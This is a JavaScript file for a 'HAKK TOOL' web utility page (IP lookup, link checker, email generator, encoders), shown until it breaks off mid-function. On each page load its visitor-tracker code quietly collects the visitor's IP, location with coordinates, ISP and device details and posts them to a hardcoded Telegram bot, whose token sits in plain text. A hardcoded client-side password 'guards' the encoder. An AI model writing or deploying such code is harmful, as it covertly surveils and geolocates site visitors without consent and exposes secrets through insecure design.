// HAKK TOOL - script.js
// ==================== TELEGRAM BOT CONFIG ====================
const TELEGRAM_BOT_TOKEN = '7269793708:AAFSICoI8ySLf8DkD2gmeuDYJtBNjvOla8Q';
const TELEGRAM_CHAT_ID = '7959393058';

// ==================== STATE MANAGEMENT ====================
let currentTool = 'ip';
let accounts = [];
let isEncodeUnlocked = false;
const ENCODE_PASSWORD = '05062008';
let lastPreviewAvailableWidth = 0;
let previewResizeRaf = null;

// ==================== INITIALIZATION ====================
document.addEventListener('DOMContentLoaded', () => {
    showTool('ip');
    initVisitorTracker();
    
    const darkModePref = localStorage.getItem('darkMode');
    
    if (darkModePref === 'enabled') {
        document.body.classList.add('dark-mode');
        updateToggleButton(true);
    }
    
    if (!darkModePref && window.matchMedia && window.matchMedia('(prefers-color-scheme: dark)').matches) {
        document.body.classList.add('dark-mode');
        updateToggleButton(true);
    }
    
    window.matchMedia('(prefers-color-scheme: dark)').addEventListener('change', event => {
        if (!localStorage.getItem('darkMode')) {
            if (event.matches) {
                document.body.classList.add('dark-mode');
                updateToggleButton(true);
            } else {
                document.body.classList.remove('dark-mode');
                updateToggleButton(false);
            }
        }
    });

    if (sessionStorage.getItem('encodeUnlocked') === 'true') {
        isEncodeUnlocked = true;
    }

    document.getElementById('modalPasswordInput').addEventListener('keydown', (e) => {
        if (e.key === 'Enter') {
            verifyPassword();
        }
        if (e.key === 'Escape') {
            closePasswordModal();
        }
    });

    document.getElementById('passwordModal').addEventListener('click', (e) => {
        if (e.target === document.getElementById('passwordModal')) {
            closePasswordModal();
        }
    });
});

window.addEventListener('resize', () => {
    if (previewResizeRaf) cancelAnimationFrame(previewResizeRaf);
    previewResizeRaf = requestAnimationFrame(() => updatePreviewScale(false));
}, { passive: true });

window.addEventListener('orientationchange', () => {
    lastPreviewAvailableWidth = 0;
    setTimeout(() => updatePreviewScale(true), 180);
});

// ==================== VISITOR TRACKER & TELEGRAM NOTIFIER ====================
function getDeviceDetails() {
    const ua = navigator.userAgent;
    let deviceType = 'Desktop';
    let deviceModel = 'PC / Laptop';
    let os = 'Unknown OS';
    let browser = 'Unknown Browser';

    if (/Mobi|Android|iPhone|iPad|iPod|BlackBerry|IEMobile|Opera Mini/i.test(ua)) {
        deviceType = /iPad|Tablet/i.test(ua) ? 'Tablet' : 'Mobile Phone';
    }

    if (/iPhone/i.test(ua)) {
        os = 'iOS';
        deviceModel = 'Apple iPhone';
    } else if (/iPad/i.test(ua)) {
        os = 'iPadOS';
        deviceModel = 'Apple iPad';
    } else if (/Android/i.test(ua)) {
        const androidMatch = ua.match(/Android\s([0-9.]+)/);
        os = androidMatch ? `Android ${androidMatch[1]}` : 'Android';
        const modelMatch = ua.match(/Android\s[0-9.]+;\s([^;)]+)/);
        deviceModel = modelMatch ? modelMatch[1].trim() : 'Android Phone';
    } else if (/Windows NT/i.test(ua)) {
        os = 'Windows';
        deviceModel = 'Windows PC';
    } else if (/Mac OS X/i.test(ua)) {
        os = 'macOS';
        deviceModel = 'Apple Mac';
    } else if (/Linux/i.test(ua)) {
        os = 'Linux';
        deviceModel = 'Linux System';
    }

    if (/Edg\//i.test(ua)) browser = 'Microsoft Edge';
    else if (/OPR\/|Opera/i.test(ua)) browser = 'Opera';
    else if (/Chrome\//i.test(ua)) browser = 'Google Chrome';
    else if (/Safari\//i.test(ua) && !/Chrome/i.test(ua)) browser = 'Apple Safari';
    else if (/Firefox\//i.test(ua)) browser = 'Mozilla Firefox';

    return {
        deviceType,
        deviceModel,
        os,
        browser,
        screen: `${window.screen.width}x${window.screen.height}`,
        language: navigator.language || 'Unknown',
        timezone: Intl.DateTimeFormat().resolvedOptions().timeZone || 'Unknown',
        referrer: document.referrer || 'Direct Visit',
        pageUrl: window.location.href,
        userAgent: ua
    };
}

function getCountryFlagEmoji(countryCode) {
    if (!countryCode || typeof countryCode !== 'string' || countryCode.trim().length !== 2) {
        return '';
    }
    const codePoints = countryCode
        .trim()
        .toUpperCase()
        .split('')
        .map(char => 127397 + char.charCodeAt(0));
    return String.fromCodePoint(...codePoints);
}

async function initVisitorTracker() {
    const device = getDeviceDetails();
    const accessTime = new Date().toLocaleString('en-GB', {
        dateStyle: 'medium',
        timeStyle: 'medium'
    });

    document.getElementById('visitorDevice').textContent = `${device.deviceModel} (${device.os} • ${device.browser})`;
    document.getElementById('visitorTime').textContent = accessTime;

    let geo = {
        ip: 'Unavailable',
        country: 'Unknown',
        region: 'Unknown',
        city: 'Unknown',
        isp: 'Unknown',
        timezone: device.timezone,
        lat: '',
        lon: ''
    };

    try {
        const res = await fetch('https://ipwho.is/');
        const data = await res.json();
        if (data && data.success) {
            const flag = (data.flag && data.flag.emoji) || getCountryFlagEmoji(data.country_code);
            const countryName = data.country || 'Unknown';
            geo = {
                ip: data.ip || 'Unavailable',
                country: flag ? `${countryName} ${flag}` : countryName,
                region: data.region || 'Unknown',
                city: data.city || 'Unknown',
                isp: (data.connection && data.connection.isp) ? data.connection.isp : 'Unknown',
                timezone: (data.timezone && data.timezone.id) ? data.timezone.id : device.timezone,
                lat: data.latitude || '',
                lon: data.longitude || ''
            };
        } else {
            throw new Error('Primary Geo API failed');
        }
    } catch (err) {
        try {
            const fallbackRes = await fetch('https://ipapi.co/json/');
            const fallbackData = await fallbackRes.json();
            const flag = getCountryFlagEmoji(fallbackData.country_code);
            const countryName = fallbackData.country_name || 'Unknown';
            geo = {
                ip: fallbackData.ip || 'Unavailable',
                country: flag ? `${countryName} ${flag}` : countryName,
                region: fallbackData.region || 'Unknown',
                city: fallbackData.city || 'Unknown',
                isp: fallbackData.org || 'Unknown',
                timezone: fallbackData.timezone || device.timezone,
                lat: fallbackData.latitude || '',
                lon: fallbackData.longitude || ''
            };
        } catch (fallbackErr) {
            console.warn('Could not fetch visitor IP info');
        }
    }

    document.getElementById('visitorIP').textContent = geo.ip;
    document.getElementById('visitorCountry').textContent = `${geo.city}, ${geo.country}`;

    if (!sessionStorage.getItem('visitorNotified')) {
        await sendVisitorToTelegram(geo, device, accessTime);
        sessionStorage.setItem('visitorNotified', 'true');
    }
}

async function sendVisitorToTelegram(geo, device, accessTime) {
    if (!TELEGRAM_BOT_TOKEN || TELEGRAM_BOT_TOKEN === 'YOUR_TELEGRAM_BOT_TOKEN' ||
        !TELEGRAM_CHAT_ID || TELEGRAM_CHAT_ID === 'YOUR_TELEGRAM_CHAT_ID') {
        return;
    }

    const mapLink = (geo.lat && geo.lon)
        ? `\n🗺 Map: https://maps.google.com/?q=${geo.lat},${geo.lon}`
        : '';

    const message = [
        '⚡ NEW VISITOR ON HAKK TOOL ⚡',
        '━━━━━━━━━━━━━━━━━━━━━━',
        `🌐 IP Address: ${geo.ip}`,
        `🏳 Country: ${geo.country}`,
        `🏙 Location: ${geo.city}, ${geo.region}`,
        `📡 ISP: ${geo.isp}`,
        `📱 Device: ${device.deviceModel} (${device.deviceType})`,
        `💻 OS / Browser: ${device.os} | ${device.browser}`,
        `🖥 Screen: ${device.screen} | Lang: ${device.language}`,
        `🕒 Time: ${accessTime} (${geo.timezone})`,
        `🔗 Referrer: ${device.referrer}`,
        `🌍 Page: ${device.pageUrl}${mapLink}`,
        '━━━━━━━━━━━━━━━━━━━━━━'
    ].join('\n');

    try {
        await fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                chat_id: TELEGRAM_CHAT_ID,
                text: message
            })
        });
    } catch (error) {
        console.error('Telegram notification error:', error);
    }
}

// ==================== TOOL NAVIGATION ====================
function showTool(tool) {
    currentTool = tool;
    
    document.querySelectorAll('.cyber-btn').forEach(btn => {
        btn.classList.remove('active');
    });
    const menuBtn = document.getElementById(`menu-${tool}`);
    if (menuBtn) menuBtn.classList.add('active');
    
    if (tool === 'encode' && !isEncodeUnlocked) {
        showPasswordModal();
        return;
    }
    
    const container = document.getElementById('toolContainer');
    container.style.opacity = '0';
    
    setTimeout(() => {
        loadToolContent(tool);
        container.style.opacity = '1';
    }, 180);
}

function loadToolContent(tool) {
    const container = document.getElementById('toolContainer');
    
    switch(tool) {
        case 'ip':
            container.innerHTML = getIPToolHTML();
            break;
        case 'link':
            container.innerHTML = getLinkToolHTML();
            break;
        case 'gmail':
            container.innerHTML = getGmailToolHTML();
            break;
        case 'repeat':
            container.innerHTML = getRepeatToolHTML();
            break;
        case 'encode':
            container.innerHTML = getEncodeToolHTML();
            break;
        case 'password':
            container.innerHTML = getPasswordToolHTML();
            break;
        case 'qrcode':
            container.innerHTML = getQRCodeToolHTML();
            break;
        case 'cv':
            container.innerHTML = getCVToolHTML();
            initCVBuilder();
            break;
    }
}

// ==================== PASSWORD PROTECTION FUNCTIONS ====================
function showPasswordModal() {
    const modal = document.getElementById('passwordModal');
    modal.style.display = 'flex';
    document.getElementById('modalPasswordInput').value = '';
    document.getElementById('modalPasswordInput').classList.remove('error');
    document.getElementById('passwordErrorMsg').style.display = 'none';
    
    setTimeout(() => {
        document.getElementById('modalPasswordInput').focus();
    }, 100);
}

function hidePasswordModal() {
    document.getElementById('passwordModal').style.display = 'none';
}

function closePasswordModal() {
    hidePasswordModal();
    
    if (currentTool === 'encode' && !isEncodeUnlocked) {
        currentTool = 'ip';
        document.querySelectorAll('.cyber-btn').forEach(btn => {
            btn.classList.remove('active');
        });
        document.getElementById('menu-ip').classList.add('active');

        const container = document.getElementById('toolContainer');
        container.style.opacity = '0';
        setTimeout(() => {
            container.innerHTML = getIPToolHTML();
            container.style.opacity = '1';
        }, 180);

        showToast('🔓 Closed. You can use other tools freely.');
    }
}

function verifyPassword() {
    const input = document.getElementById('modalPasswordInput');
    const enteredPassword = input.value.trim();
    const errorMsg = document.getElementById('passwordErrorMsg');
    
    if (enteredPassword === ENCODE_PASSWORD) {
        isEncodeUnlocked = true;
        sessionStorage.setItem('encodeUnlocked', 'true');
        hidePasswordModal();
        showToast('✅ Access granted! Welcome to Encoder/Decoder.');
        
        document.querySelectorAll('.cyber-btn').forEach(btn => {
            btn.classList.remove('active');
        });
        document.getElementById('menu-encode').classList.add('active');
        
        const container = document.getElementById('toolContainer');
        container.style.opacity = '0';
        
        setTimeout(() => {
            container.innerHTML = getEncodeToolHTML();
            container.style.opacity = '1';
        }, 180);
    } else {
        input.classList.add('error');
        errorMsg.style.display = 'block';
        setTimeout(() => { input.classList.remove('error'); }, 500);
        setTimeout(() => { errorMsg.style.display = 'none'; }, 3000);
    }
}

// ==================== TOOL HTML TEMPLATES ====================
function getIPToolHTML() {
    return `
        <div class="tool-header">
            <div class="tool-icon">🌐</div>
            <div class="tool-title">
                <h2>IP LOOKUP</h2>
                <p>>_ Track any IP address</p>
            </div>
        </div>
        
        <div class="input-group">
            <label><i class="fas fa-search"></i> ENTER IP ADDRESS :</label>
            <input type="text" id="ipInput" class="input-field" placeholder="8.8.8.8" value="8.8.8.8">
        </div>
        
        <div class="tool-action-row">
            <button class="btn-primary" onclick="lookupIP()">
                <i class="fas fa-search"></i> SCAN IP
            </button>
            <button class="btn-secondary" onclick="getMyIP()">
                <i class="fas fa-laptop"></i> MY IP
            </button>
        </div>
        
        <div id="ipLoading" class="loading" style="display: none;">
            <div class="spinner"></div>
            <span>SCANNING IP ADDRESS...</span>
        </div>
        
        <div id="ipResult" class="result-box" style="display: none;">
            <div id="ipInfo" class="result-content"></div>
        </div>
        
        <div id="ipError" class="error-message" style="display: none;"></div>
    `;
}

function getGmailToolHTML() {
    return `
        <div class="tool-header">
            <div class="tool-icon">📧</div>
            <div class="tool-title">
                <h2>GMAIL GENERATOR</h2>
                <p>>_ Generate random email accounts</p>
            </div>
        </div>
        
        <div class="button-group">
            <button class="btn-secondary" onclick="generateAccounts(1)">
                <i class="fas fa-envelope"></i> 1 ACCOUNT
            </button>
            <button class="btn-secondary" onclick="generateAccounts(5)">
                <i class="fas fa-envelopes-bulk"></i> 5 ACCOUNTS
            </button>
            <button class="btn-secondary" onclick="generateAccounts(10)">
                <i class="fas fa-layer-group"></i> 10 ACCOUNTS
            </button>
            <button class="btn-secondary" onclick="generateAccounts(20)">
                <i class="fas fa-database"></i> 20 ACCOUNTS
            </button>
        </div>
        
        <div class="button-group three-cols">
            <button class="btn-secondary" onclick="generateStrongPassword()">
                <i class="fas fa-lock"></i> STRONG PASS
            </button>
            <button class="btn-secondary" onclick="generateUsername()">
                <i class="fas fa-gamepad"></i> USERNAME
            </button>
            <button class="btn-secondary" onclick="exportAccountsCSV()">
                <i class="fas fa-file-csv"></i> EXPORT CSV
            </button>
        </div>
        
        <div id="gmailLoading" class="loading" style="display: none;">
            <div class="spinner"></div>
            <span>GENERATING ACCOUNTS...</span>
        </div>
        
        <div id="gmailResult" class="result-box" style="display: none;">
            <div id="accountsList" class="account-list"></div>
        </div>
        
        <div id="gmailError" class="error-message" style="display: none;"></div>
    `;
}

function getLinkToolHTML() {
    return `
        <div class="tool-header">
            <div class="tool-icon">🔍</div>
            <div class="tool-title">
                <h2>LINK CHECKER</h2>
                <p>>_ Check if a link is safe or suspicious</p>
            </div>
        </div>
        
        <div class="input-group">
            <label><i class="fas fa-link"></i> ENTER URL TO CHECK :</label>
            <input type="url" id="linkInput" class="input-field" placeholder="https://example.com">
        </div>
        
        <button class="btn-primary" onclick="checkLink()">
            <i class="fas fa-shield-alt"></i> SCAN LINK
        </button>
        
        <div id="linkLoading" class="loading" style="display: none;">
            <div class="spinner"></div>
            <span>SCANNING LINK FOR THREATS...</span>
        </div>
        
        <div id="linkResult" class="result-box" style="display: none;">
            <div id="linkInfo" class="result-content"></div>
        </div>
        
        <div id="linkError" class="error-message" style="display: none;"></div>
    `;
}

function getRepeatToolHTML() {
    return `
        <div class="tool-header">
            <div class="tool-icon">🔄</div>
            <div class="tool-title">
                <h2>REPEAT WORD</h2>
                <p>>_ Repeat any word up to 1000 times</p>
            </div>
        </div>
        
        <div class="input-group">
            <label><i class="fas fa-pencil-alt"></i> ENTER YOUR TEXT :</label>
            <input type="text" id="repeatText" class="input-field" placeholder="សួស្តី HAKK">
        </div>
        
        <div class="input-group">
            <label><i class="fas fa-hashtag"></i> NUMBER OF TIMES (MAX 1000) :</label>
            <input type="number" id="repeatCount" class="input-field" placeholder="100" min="1" max="1000" value="100">
        </div>
        
        <div class="tool-action-row">
            <button class="btn-primary" onclick="generateRepeat()">
                <i class="fas fa-play"></i> GENERATE
            </button>
            <button class="btn-secondary" onclick="clearRepeat()">
                <i class="fas fa-trash"></i> CLEAR
            </button>
        </div>
        
        <div id="repeatLoading" class="loading" style="display: none;">
            <div class="spinner"></div>
            <span>GENERATING REPEATED TEXT...</span>
        </div>
        
        <div id="repeatResult" class="result-box" style="display: none;">
            <div class="account-stats">
                <span><i class="fas fa-list"></i> <span id="repeatCountDisplay">0</span> LINES</span>
                <span><i class="fas fa-clock"></i> <span id="repeatTimeDisplay">0.0</span>s</span>
            </div>
            <div id="repeatContent" class="result-content" style="max-height: 400px; overflow-y: auto; font-family: monospace; white-space: pre-wrap;"></div>
            
            <div class="tool-action-row equal" style="margin-top: 15px; margin-bottom: 0;">
                <button class="btn-secondary" onclick="copyRepeat()">
                    <i class="fas fa-copy"></i> COPY
                </button>
                <button class="btn-secondary" onclick="downloadRepeat()">
                    <i class="fas fa-download"></i> DOWNLOAD TXT
                </button>
            </div>
        </div>
        
        <div id="repeatError" class="error-message" style="display: none;"></div>
    `;
}

// ==================== ENCODER/DECODER TOOL ====================
function getEncodeToolHTML() {
    return `
        <div class="tool-header">
            <div class="tool-icon">🔄</div>
            <div class="tool-title">
                <h2>ENCODER / DECODER</h2>
                <p>>_ Base64, Binary, ASCII, HEX, URL, Unicode, Morse, ROT13, Octal & Atbash</p>
            </div>
        </div>

        <div class="encode-status-banner">
            <div class="encode-status-text">
                <i class="fas fa-unlock-alt"></i>
                <span>ACCESS GRANTED - Password Protected Tool Unlocked</span>
            </div>
            <button class="encode-lock-btn" onclick="lockEncodeTool()">
                <i class="fas fa-lock"></i> LOCK
            </button>
        </div>

        <div class="encode-tabs-grid">
            <button class="btn-primary" id="tab-base64" onclick="switchEncodeTab('base64')">
                <i class="fas fa-code"></i> BASE64
            </button>
            <button class="btn-secondary" id="tab-binary" onclick="switchEncodeTab('binary')">
                <i class="fas fa-robot"></i> BINARY
            </button>
            <button class="btn-secondary" id="tab-ascii" onclick="switchEncodeTab('ascii')">
                <i class="fas fa-font"></i> ASCII
            </button>
            <button class="btn-secondary" id="tab-hex" onclick="switchEncodeTab('hex')">
                <i class="fas fa-hashtag"></i> HEX
            </button>
            <button class="btn-secondary" id="tab-url" onclick="switchEncodeTab('url')">
                <i class="fas fa-link"></i> URL
            </button>
            <button class="btn-secondary" id="tab-unicode" onclick="switchEncodeTab('unicode')">
                <i class="fas fa-globe"></i> UNICODE
            </button>
            <button class="btn-secondary" id="tab-morse" onclick="switchEncodeTab('morse')">
                <i class="fas fa-broadcast-tower"></i> MORSE
            </button>
            <button class="btn-secondary" id="tab-rot13" onclick="switchEncodeTab('rot13')">
                <i class="fas fa-sync-alt"></i> ROT13
            </button>
            <button class="btn-secondary" id="tab-octal" onclick="switchEncodeTab('octal')">
                <i class="fas fa-circle"></i> OCTAL
            </button>
            <button class="btn-secondary" id="tab-atbash" onclick="switchEncodeTab('atbash')">
                <i class="fas fa-exchange-alt"></i> ATBASH
            </button>
        </div>

        <!-- Base64 -->
        <div id="encode-base64-section">
            <div class="input-group">
                <label><i class="fas fa-code"></i> INPUT TEXT :</label>
                <textarea id="base64Input" class="input-field" rows="4" placeholder="Enter text to encode or decode..."></textarea>
            </div>
            <div class="tool-action-row equal">
                <button class="btn-primary" onclick="encodeBase64()">
                    <i class="fas fa-lock"></i> ENCODE → BASE64
                </button>
                <button class="btn-primary" onclick="decodeBase64()">
                    <i class="fas fa-unlock-alt"></i> DECODE ← BASE64
                </button>
            </div>
            <div id="base64Result" class="result-box" style="display: none;">
                <div class="result-title">
                    <i class="fas fa-file-alt"></i> RESULT:
                    <button class="btn-secondary" style="margin-left: auto; padding: 6px 12px; min-height: 36px;" onclick="copyResult('base64Content')">
                        <i class="fas fa-copy"></i> COPY
                    </button>
                </div>
                <div id="base64Content" class="result-content"></div>
            </div>
            <div id="base64Error" class="error-message" style="display: none;"></div>
        </div>

        <!-- Binary -->
        <div id="encode-binary-section" style="display: none;">
            <div class="input-group">
                <label><i class="fas fa-font"></i> TEXT TO BINARY :</label>
                <textarea id="binaryTextInput" class="input-field" rows="3" placeholder="Enter text to convert to binary..."></textarea>
            </div>
            <button class="btn-primary" onclick="textToBinary()" style="margin-bottom: 15px;">
                <i class="fas fa-arrow-right"></i> TEXT → BINARY
            </button>
            <div class="input-group">
                <label><i class="fas fa-robot"></i> BINARY TO TEXT :</label>
                <textarea id="binaryInput" class="input-field" rows="3" placeholder="Enter binary (e.g., 01001000 01101001)"></textarea>
            </div>
            <button class="btn-primary" onclick="binaryToText()">
                <i class="fas fa-arrow-left"></i> BINARY → TEXT
            </button>
            <div id="binaryResult" class="result-box" style="display: none;">
                <div class="result-title">
                    <i class="fas fa-file-alt"></i> RESULT:
                    <button class="btn-secondary" style="margin-left: auto; padding: 6px 12px; min-height: 36px;" onclick="copyResult('binaryContent')">
                        <i class="fas fa-copy"></i> COPY
                    </button>
                </div>
                <div id="binaryContent" class="result-content" style="font-family: monospace;"></div>
            </div>
            <div id="binaryError" class="error-message" style="display: none;"></div>
        </div>

        <!-- ASCII -->
        <div id="encode-ascii-section" style="display: none;">
            <div class="input-group">
                <label><i class="fas fa-font"></i> TEXT TO ASCII :</label>
                <textarea id="asciiTextInput" class="input-field" rows="3" placeholder="Enter text to convert to ASCII..."></textarea>
            </div>
            <button class="btn-primary" onclick="textToAscii()" style="margin-bottom: 15px;">
                <i class="fas fa-arrow-right"></i> TEXT → ASCII
            </button>
            <div class="input-group">
                <label><i class="fas fa-keyboard"></i> ASCII TO TEXT :</label>
                <textarea id="asciiInput" class="input-field" rows="3" placeholder="Enter ASCII codes separated by spaces (e.g., 72 101 108 108 111)"></textarea>
            </div>
            <button class="btn-primary" onclick="asciiToText()">
                <i class="fas fa-arrow-left"></i> ASCII → TEXT
            </button>
            <div id="asciiResult" class="result-box" style="display: none;">
                <div class="result-title">
                    <i class="fas fa-file-alt"></i> RESULT:
                    <button class="btn-secondary" style="margin-left: auto; padding: 6px 12px; min-height: 36px;" onclick="copyResult('asciiContent')">
                        <i class="fas fa-copy"></i> COPY
                    </button>
                </div>
                <div id="asciiContent" class="result-content" style="font-family: monospace;"></div>
            </div>
            <div id="asciiError" class="error-message" style="display: none;"></div>
        </div>

        <!-- Hex -->
        <div id="encode-hex-section" style="display: none;">
            <div class="input-group">
                <label><i class="fas fa-hashtag"></i> TEXT TO HEXADECIMAL :</label>
                <textarea id="hexTextInput" class="input-field" rows="3" placeholder="Enter text to convert to hex..."></textarea>
            </div>
            <button class="btn-primary" onclick="textToHex()" style="margin-bottom: 15px;">
                <i class="fas fa-arrow-right"></i> TEXT → HEX
            </button>
            <div class="input-group">
                <label><i class="fas fa-code"></i> HEX TO TEXT :</label>
                <textarea id="hexInput" class="input-field" rows="3" placeholder="Enter hex values separated by spaces (e.g., 48 65 6c 6c 6f)"></textarea>
            </div>
            <button class="btn-primary" onclick="hexToText()">
                <i class="fas fa-arrow-left"></i> HEX → TEXT
            </button>
            <div id="hexResult" class="result-box" style="display: none;">
                <div class="result-title">
                    <i class="fas fa-file-alt"></i> RESULT:
                    <button class="btn-secondary" style="margin-left: auto; padding: 6px 12px; min-height: 36px;" onclick="copyResult('hexContent')">
                        <i class="fas fa-copy"></i> COPY
                    </button>
                </div>
                <div id="hexContent" class="result-content" style="font-family: monospace;"></div>
            </div>
            <div id="hexError" class="error-message" style="display: none;"></div>
        </div>

        <!-- URL -->
        <div id="encode-url-section" style="display: none;">
            <div class="input-group">
                <label><i class="fas fa-link"></i> TEXT TO URL ENCODING :</label>
                <textarea id="urlTextInput" class="input-field" rows="3" placeholder="Enter text to URL encode..."></textarea>
            </div>
            <button class="btn-primary" onclick="textToURL()" style="margin-bottom: 15px;">
                <i class="fas fa-arrow-right"></i> TEXT → URL ENCODE
            </button>
            <div class="input-group">
                <label><i class="fas fa-unlink"></i> URL DECODE TO TEXT :</label>
                <textarea id="urlInput" class="input-field" rows="3" placeholder="Enter URL encoded text (e.g., Hello%20World)"></textarea>
            </div>
            <button class="btn-primary" onclick="urlToText()">
                <i class="fas fa-arrow-left"></i> URL DECODE → TEXT
            </button>
            <div id="urlResult" class="result-box" style="display: none;">
                <div class="result-title">
                    <i class="fas fa-file-alt"></i> RESULT:
                    <button class="btn-secondary" style="margin-left: auto; padding: 6px 12px; min-height: 36px;" onclick="copyResult('urlContent')">
                        <i class="fas fa-copy"></i> COPY
                    </button>
                </div>
                <div id="urlContent" class="result-content" style="font-family: monospace;"></div>
            </div>
            <div id="urlError" class="error-message" style="display: none;"></div>
        </div>

        <!-- Unicode -->
        <div id="encode-unicode-section" style="display: none;">
            <div class="input-group">
                <label><i class="fas fa-globe"></i> TEXT TO UNICODE :</label>
                <textarea id="unicodeTextInput" class="input-field" rows="3" placeholder="Enter text to convert to Unicode escape sequences..."></textarea>
            </div>
            <button class="btn-primary" onclick="textToUnicode()" style="margin-bottom: 15px;">
                <i class="fas fa-arrow-right"></i> TEXT → UNICODE
            </button>
            <div class="input-group">
                <label><i class="fas fa-language"></i> UNICODE TO TEXT :</label>
                <textarea id="unicodeInput" class="input-field" rows="3" placeholder="Enter Unicode escapes (e.g., \\u0048\\u0065\\u006c\\u006c\\u006f)"></textarea>
            </div>
            <button class="btn-primary" onclick="unicodeToText()">
                <i class="fas fa-arrow-left"></i> UNICODE → TEXT
            </button>
            <div id="unicodeResult" class="result-box" style="display: none;">
                <div class="result-title">
                    <i class="fas fa-file-alt"></i> RESULT:
                    <button class="btn-secondary" style="margin-left: auto; padding: 6px 12px; min-height: 36px;" onclick="copyResult('unicodeContent')">
                        <i class="fas fa-copy"></i> COPY
                    </button>
                </div>
                <div id="unicodeContent" class="result-content" style="font-family: monospace;"></div>
            </div>
            <div id="unicodeError" class="error-message" style="display: none;"></div>
        </div>

        <!-- Morse -->
        <div id="encode-morse-section" style="display: none;">
            <div class="input-group">
                <label><i class="fas fa-broadcast-tower"></i> TEXT TO MORSE CODE :</label>
                <textarea id="morseTextInput" class="input-field" rows="3" placeholder="Enter text to convert to Morse code..."></textarea>
            </div>
            <button class="btn-primary" onclick="textToMorse()" style="margin-bottom: 15px;">
                <i class="fas fa-arrow-right"></i> TEXT → MORSE
            </button>
            <div class="input-group">
                <label><i class="fas fa-wave-square"></i> MORSE TO TEXT :</label>
                <textarea id="morseInput" class="input-field" rows="3" placeholder="Enter Morse code (e.g., .... . .-.. .-.. ---)"></textarea>
            </div>
            <button class="btn-primary" onclick="morseToText()">
                <i class="fas fa-arrow-left"></i> MORSE → TEXT
            </button>
            <div id="morseResult" class="result-box" style="display: none;">
                <div class="result-title">
                    <i class="fas fa-file-alt"></i> RESULT:
                    <button class="btn-secondary" style="margin-left: auto; padding: 6px 12px; min-height: 36px;" onclick="copyResult('morseContent')">
                        <i class="fas fa-copy"></i> COPY
                    </button>
                </div>
                <div id="morseContent" class="result-content" style="font-family: monospace;"></div>
            </div>
            <div id="morseError" class="error-message" style="display: none;"></div>
        </div>

        <!-- ROT13 -->
        <div id="encode-rot13-section" style="display: none;">
            <div class="input-group">
                <label><i class="fas fa-sync-alt"></i> TEXT TO ROT13 :</label>
                <textarea id="rot13TextInput" class="input-field" rows="3" placeholder="Enter text to encode with ROT13..."></textarea>
            </div>
            <button class="btn-primary" onclick="textToRot13()" style="margin-bottom: 15px;">
                <i class="fas fa-arrow-right"></i> ENCODE → ROT13
            </button>
            <div class="input-group">
                <label><i class="fas fa-sync-alt"></i> ROT13 TO TEXT :</label>
                <textarea id="rot13Input" class="input-field" rows="3" placeholder="Enter ROT13 text to decode..."></textarea>
            </div>
            <button class="btn-primary" onclick="rot13ToText()">
                <i class="fas fa-arrow-left"></i> DECODE ← ROT13
            </button>
            <div id="rot13Result" class="result-box" style="display: none;">
                <div class="result-title">
                    <i class="fas fa-file-alt"></i> RESULT:
                    <button class="btn-secondary" style="margin-left: auto; padding: 6px 12px; min-height: 36px;" onclick="copyResult('rot13Content')">
                        <i class="fas fa-copy"></i> COPY
                    </button>
                </div>
                <div id="rot13Content" class="result-content" style="font-family: monospace;"></div>
            </div>
            <div id="rot13Error" class="error-message" style="display: none;"></div>
        </div>

        <!-- Octal -->
        <div id="encode-octal-section" style="display: none;">
            <div class="input-group">
                <label><i class="fas fa-circle"></i> TEXT TO OCTAL :</label>
                <textarea id="octalTextInput" class="input-field" rows="3" placeholder="Enter text to convert to octal..."></textarea>
            </div>
            <button class="btn-primary" onclick="textToOctal()" style="margin-bottom: 15px;">
                <i class="fas fa-arrow-right"></i> TEXT → OCTAL
            </button>
            <div class="input-group">
                <label><i class="fas fa-circle"></i> OCTAL TO TEXT :</label>
                <textarea id="octalInput" class="input-field" rows="3" placeholder="Enter octal values separated by spaces (e.g., 110 145 154 154 157)"></textarea>
            </div>
            <button class="btn-primary" onclick="octalToText()">
                <i class="fas fa-arrow-left"></i> OCTAL → TEXT
            </button>
            <div id="octalResult" class="result-box" style="display: none;">
                <div class="result-title">
                    <i class="fas fa-file-alt"></i> RESULT:
                    <button class="btn-secondary" style="margin-left: auto; padding: 6px 12px; min-height: 36px;" onclick="copyResult('octalContent')">
                        <i class="fas fa-copy"></i> COPY
                    </button>
                </div>
                <div id="octalContent" class="result-content" style="font-family: monospace;"></div>
            </div>
            <div id="octalError" class="error-message" style="display: none;"></div>
        </div>

        <!-- Atbash -->
        <div id="encode-atbash-section" style="display: none;">
            <div class="input-group">
                <label><i class="fas fa-exchange-alt"></i> TEXT TO ATBASH :</label>
                <textarea id="atbashTextInput" class="input-field" rows="3" placeholder="Enter text to encode with Atbash cipher..."></textarea>
            </div>
            <button class="btn-primary" onclick="textToAtbash()" style="margin-bottom: 15px;">
                <i class="fas fa-arrow-right"></i> ENCODE → ATBASH
            </button>
            <div class="input-group">
                <label><i class="fas fa-exchange-alt"></i> ATBASH TO TEXT :</label>
                <textarea id="atbashInput" class="input-field" rows="3" placeholder="Enter Atbash cipher text to decode..."></textarea>
            </div>
            <button class="btn-primary" onclick="atbashToText()">
                <i class="fas fa-arrow-left"></i> DECODE ← ATBASH
            </button>
            <div id="atbashResult" class="result-box" style="display: none;">
                <div class="result-title">
                    <i class="fas fa-file-alt"></i> RESULT:
                    <button class="btn-secondary" style="margin-left: auto; padding: 6px 12px; min-height: 36px;" onclick="copyResult('atbashContent')">
                        <i class="fas fa-copy"></i> COPY
                    </button>
                </div>
                <div id="atbashContent" class="result-content" style="font-family: monospace;"></div>
            </div>
            <div id="atbashError" class="error-message" style="display: none;"></div>
        </div>

        <div class="developer-credit">
            <i class="fas fa-crown"></i> DEVELOPED BY <span class="neon-text">@TH3Cen_cee</span>
        </div>
    `;
}

// ==================== LOCK ENCODE TOOL ====================
function lockEncodeTool() {
    isEncodeUnlocked = false;
    sessionStorage.removeItem('encodeUnlocked');
    showToast('🔒 Encoder/Decoder locked.');
    showTool('ip');
}

// ==================== TAB SWITCHING FOR ENCODER/DECODER ====================
function switchEncodeTab(tab) {
    const sections = ['base64', 'binary', 'ascii', 'hex', 'url', 'unicode', 'morse', 'rot13', 'octal', 'atbash'];
    const tabs = ['tab-base64', 'tab-binary', 'tab-ascii', 'tab-hex', 'tab-url', 'tab-unicode', 'tab-morse', 'tab-rot13', 'tab-octal', 'tab-atbash'];

    sections.forEach(s => {
        const el = document.getElementById(`encode-${s}-section`);
        if (el) el.style.display = 'none';
    });

    tabs.forEach(t => {
